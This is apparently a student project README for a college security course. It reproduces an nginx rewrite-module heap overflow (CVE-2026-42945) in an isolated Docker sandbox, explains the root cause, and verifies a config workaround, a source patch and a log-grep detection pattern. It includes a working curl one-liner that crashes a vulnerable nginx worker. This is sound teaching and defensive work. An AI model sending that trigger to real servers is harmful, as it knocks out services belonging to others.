# CVE-2026-42945 — NGINX Rift: Exploitation and Defense in an Isolated Sandbox

**Course:** CSIS 4450 — OS and Multimedia Cybersecurity, Douglas College
**Project Track:** A — Historical Vulnerability Exploitation and Defense

## 1. Summary
NGINX Rift (CVE-2026-42945) is a heap buffer overflow in nginx's `ngx_http_rewrite_module`, reachable by an unauthenticated remote attacker against servers that use a vulnerable `rewrite` + `set` configuration. Disclosed 13 May 2026. Severity: CVSS v4.0 9.2 (Critical). This project reproduces the vulnerability in an isolated Docker sandbox, demonstrates its denial-of-service impact, and verifies two independent defenses plus a detection method.

## 2. Affected and Fixed Versions
- Affected: nginx Open Source 0.6.27–1.30.0, NGINX Plus R32–R36
- Fixed: nginx Open Source 1.30.1 and 1.31.0

## 3. Root Cause
nginx's script engine runs in two passes: a length pass that sizes the output buffer, then a copy pass that writes it. The `is_args` flag is set on the main engine when a rewrite replacement contains `?`, but the length pass runs on a fresh sub-engine where it is still 0. So the length pass reserves the raw byte count while the copy pass URI-escapes (each `+` becomes `%2B`, 3 bytes), writing more than was reserved and overflowing the heap. The official fix is one line, `e->is_args = 0;`, in `ngx_http_script_regex_end_code()`.

## 4. Reproduction
Build the sandbox:
`sudo docker compose -f env/docker-compose.yml up -d`

Trigger the overflow (denial of service):
`curl -s "http://127.0.0.1:19321/api/$(printf '+%.0s' {1..3000})" > /dev/null`
`sudo docker exec nginx-rift-nginx-1 tail -5 /app/logs/error.log`
The log shows `free(): invalid next size` and `worker process exited on signal 6`.

## 5. Mitigations (both verified)
- **A. Config workaround:** change the unnamed capture `(.*)` to a named capture `(?<path>.*)` and `$1` to `$path`. Named captures use a different, unaffected code path.
- **B. Source patch:** add `e->is_args = 0;` in `ngx_http_script_regex_end_code()` at build time. With the vulnerable config still in place, the same attack no longer crashes nginx.

## 6. Detection
Enable the access log, then match the attack signature:
`grep -cE '\+{30,}' /app/logs/access.log`
A count above zero flags the attack, and this works even on a patched server.

## 7. Limitations and Lessons Learned
The public proof-of-concept was not portable. It hardcodes heap and libc base addresses plus a heap-offset table tuned to the author's host, which depend on the host kernel even with ASLR off. The overflow (crash) reproduced on every host, but full remote code execution did not. AlmaLinux independently reproduced the vulnerability across its releases, and the Cloud Security Alliance notes that reliable RCE on ASLR-enabled systems remains an open research question. So the overflow is widely confirmed while a portable, reliable RCE is not. Lesson: a vulnerability existing is not the same as a working, portable exploit.

## 8. Attribution
- Vulnerability research and proof-of-concept: depthfirst (DepthFirstDisclosures/Nginx-Rift)
- Guided walkthrough: TryHackMe NGINX Rift room
- AI assistance was used for guidance; key prompts and responses are submitted separately per course policy.

## 9. Safety and Ethics
All testing was performed in an offline, host-only VirtualBox sandbox. No scans or exploits were run against campus, public, or third-party systems.
